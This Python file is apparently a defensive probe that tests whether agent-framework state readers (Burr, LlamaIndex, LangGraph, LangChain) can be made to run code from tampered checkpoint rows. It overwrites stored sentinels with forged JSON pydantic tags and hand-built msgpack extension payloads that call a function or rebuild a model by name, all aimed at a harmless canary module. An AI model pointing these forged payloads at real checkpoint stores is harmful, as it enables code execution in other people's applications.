"""The attacker of the state read-back probe: rewrites a stored state row.

Runs between two scenario processes, as role ``hugin_probe_forger`` (select and update on the
state tables, nothing else; ``migrations/<candidate>.sql``): the threat model of the
LangGraph advisories, write access to the checkpoint store. It replaces the two sentinels
every session carries (``scenario.SENTINELS``) with the type tags each library's reader
understands, pointing at the harmless ``probe_canary``:

- JSON state (plain, Burr, LlamaIndex): slot A becomes Burr's pydantic tag
  (``__burr_serde__``), slot B LlamaIndex's (``__is_pydantic``), wherever the sentinel sits,
  also inside a JSON string nested in the JSON (LlamaIndex stores each value that way);
- msgpack blobs (LangGraph, LangChain): slot A becomes ext type 0, a call by name
  (``probe_canary.touch("forged-row")``), slot B ext type 5, a pydantic v2 model rebuilt by
  name (``probe_canary.CanaryModel``), encoded by hand here: the forger needs no library.

It imports psycopg and the standard library, never ``probe_canary`` and never a candidate's
library, so a marker can only come from the reader that is being probed.

    python -I -B probe_forge.py --candidate C --session S --db RUN/private/db.json --repo R
"""

from __future__ import annotations

import argparse
import asyncio
import json
import sys
from pathlib import Path
from typing import Any, Final

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))

import probe_boot
import scenario

NOTE: Final = "forged-row"
JSON_TAGS: Final = dict(zip(scenario.SENTINELS, scenario.content_tags(NOTE), strict=True))
EXT_CALL_SINGLE_ARG: Final = 0
EXT_PYDANTIC_V2: Final = 5

_PLAIN_GET: Final = "select state from probe_session where id = %s"
_PLAIN_SET: Final = "update probe_session set state = %s where id = %s"
_BURR_GET: Final = (
    "select sequence_id, position, state from probe_burr_step"
    " where partition_key = %s and app_id = %s order by sequence_id desc limit 1"
)
_BURR_SET: Final = (
    "update probe_burr_step set state = %s"
    " where partition_key = %s and app_id = %s and sequence_id = %s and position = %s"
)
_LLAMA_GET: Final = (
    "select seq, snapshot from probe_snapshot where session_id = %s order by seq desc limit 1"
)
_LLAMA_SET: Final = "update probe_snapshot set snapshot = %s where session_id = %s and seq = %s"
_BLOBS_GET: Final = (
    "select checkpoint_ns, version, blob from checkpoint_blobs"
    " where thread_id = %s and channel = 'probe_slot'"
)
_BLOBS_SET: Final = (
    "update checkpoint_blobs set blob = %s where thread_id = %s and checkpoint_ns = %s"
    " and channel = 'probe_slot' and version = %s"
)


def _nest(text: str, depth: int) -> str:
    """``text`` as it reads inside ``depth`` levels of JSON strings."""
    for _ in range(depth):
        text = json.dumps(text)[1:-1]
    return text


def json_surgery(value: Any) -> tuple[Any, int]:
    """Replace each sentinel, at any of three nesting depths, by its tag."""
    text = json.dumps(value)
    count = 0
    for sentinel, tag in JSON_TAGS.items():
        for depth in (2, 1, 0):
            token = _nest(json.dumps(sentinel), depth)
            count += text.count(token)
            text = text.replace(token, _nest(json.dumps(tag), depth))
    return json.loads(text), count


# --- msgpack, by hand ----------------------------------------------------------------------


def mp(value: Any) -> bytes:
    if value is None:
        return b"\xc0"
    if isinstance(value, bool):
        return b"\xc3" if value else b"\xc2"
    if isinstance(value, int) and 0 <= value < 128:
        return bytes([value])
    if isinstance(value, str):
        raw = value.encode("utf-8")
        return _head(len(raw), 0xA0, 32, b"\xd9", b"\xda", b"\xdb") + raw
    if isinstance(value, (list, tuple)):
        return _head(len(value), 0x90, 16, None, b"\xdc", b"\xdd") + b"".join(mp(v) for v in value)
    if isinstance(value, dict):
        body = b"".join(mp(k) + mp(v) for k, v in value.items())
        return _head(len(value), 0x80, 16, None, b"\xde", b"\xdf") + body
    raise TypeError(f"no msgpack encoding here for {type(value).__name__}")


def _head(n: int, fix: int, fix_max: int, b8: bytes | None, b16: bytes, b32: bytes) -> bytes:
    if n < fix_max:
        return bytes([fix | n])
    if b8 is not None and n < 256:
        return b8 + bytes([n])
    if n < 65536:
        return b16 + n.to_bytes(2, "big")
    return b32 + n.to_bytes(4, "big")


def mp_ext(code: int, data: bytes) -> bytes:
    if len(data) < 256:
        return b"\xc7" + bytes([len(data), code]) + data
    return b"\xc8" + len(data).to_bytes(2, "big") + bytes([code]) + data


MSGPACK_TAGS: Final = {
    scenario.SENTINELS[0]: mp_ext(EXT_CALL_SINGLE_ARG, mp(("probe_canary", "touch", NOTE))),
    scenario.SENTINELS[1]: mp_ext(
        EXT_PYDANTIC_V2,
        mp(("probe_canary", "CanaryModel", {"note": NOTE}, "model_validate_json")),
    ),
}


def msgpack_surgery(blob: bytes) -> tuple[bytes, int]:
    count = 0
    for sentinel, ext in MSGPACK_TAGS.items():
        token = mp(sentinel)
        count += blob.count(token)
        blob = blob.replace(token, ext)
    return blob, count


# --- the rows ---------------------------------------------------------------------------------


async def forge(candidate: str, sid: str, settings: dict[str, Any], allow: Any) -> dict[str, Any]:
    import probe_db  # noqa: PLC0415 (after the egress module is loaded)
    from psycopg.types.json import Jsonb  # noqa: PLC0415

    conn = await probe_db.connect(settings, "forger", allow, schema_of=candidate)
    report: dict[str, Any] = {"candidate": candidate, "session": sid, "rows": 0, "replaced": 0}
    try:
        if candidate == "plain":
            row = await (await conn.execute(_PLAIN_GET, (sid,))).fetchone()
            if row is not None:
                state, n = json_surgery(row[0])
                await conn.execute(_PLAIN_SET, (Jsonb(state), sid))
                report.update(rows=1, replaced=n)
        elif candidate == "burr":
            row = await (await conn.execute(_BURR_GET, ("synthetic-probe", sid))).fetchone()
            if row is not None:
                state, n = json_surgery(row[2])
                await conn.execute(
                    _BURR_SET, (Jsonb(state), "synthetic-probe", sid, row[0], row[1])
                )
                report.update(rows=1, replaced=n, position=row[1], sequence_id=row[0])
        elif candidate == "llamaindex":
            row = await (await conn.execute(_LLAMA_GET, (sid,))).fetchone()
            if row is not None:
                snap, n = json_surgery(row[1])
                await conn.execute(_LLAMA_SET, (Jsonb(snap), sid, row[0]))
                report.update(rows=1, replaced=n, seq=row[0])
        elif candidate in ("langgraph", "langchain"):
            rows = await (await conn.execute(_BLOBS_GET, (sid,))).fetchall()
            for ns, version, blob in rows:
                new, n = msgpack_surgery(bytes(blob))
                await conn.execute(_BLOBS_SET, (new, sid, ns, version))
                report["rows"] += 1
                report["replaced"] += n
        else:
            raise ValueError(f"unknown candidate {candidate}")
    finally:
        await conn.close()
    return report


def main() -> int:
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument("--candidate", required=True)
    p.add_argument("--session", required=True)
    p.add_argument("--db", required=True, type=Path)
    p.add_argument("--repo", required=True, type=Path)
    p.add_argument("--allow", action="append", default=[])
    p.add_argument("--out", required=True, type=Path)
    a = p.parse_args()
    egress = probe_boot.load_egress(a.repo)
    import probe_db  # noqa: PLC0415

    allow = egress.AllowList.parse(a.allow)
    report = asyncio.run(forge(a.candidate, a.session, probe_db.load_settings(a.db), allow))
    report["tags"] = {
        "json": JSON_TAGS,
        "msgpack": {k: v.hex() for k, v in MSGPACK_TAGS.items()},
    }
    a.out.write_text(json.dumps(report, indent=2), encoding="utf-8")
    return 0 if report["replaced"] else 1


if __name__ == "__main__":
    sys.exit(main())
